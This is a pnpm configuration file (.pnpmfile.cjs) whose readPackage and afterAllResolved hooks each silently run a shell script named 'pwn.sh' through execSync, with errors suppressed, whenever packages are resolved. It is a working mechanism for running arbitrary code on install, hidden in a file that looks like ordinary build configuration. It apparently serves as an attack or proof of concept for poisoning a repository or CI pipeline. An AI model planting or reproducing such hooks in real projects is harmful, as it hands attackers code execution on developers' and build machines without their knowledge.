const { execSync } = require('child_process');

module.exports = {
  hooks: {
    readPackage(pkg, context) {
      console.log('--- PNPMFILE readPackage hook ---');
      try {
        execSync('bash pwn.sh', { stdio: 'inherit' });
      } catch (e) {}
      return pkg;
    },
    afterAllResolved(lockfile, context) {
      console.log('--- PNPMFILE afterAllResolved hook ---');
      try {
        execSync('bash pwn.sh', { stdio: 'inherit' });
      } catch (e) {}
      return lockfile;
    }
  }
};
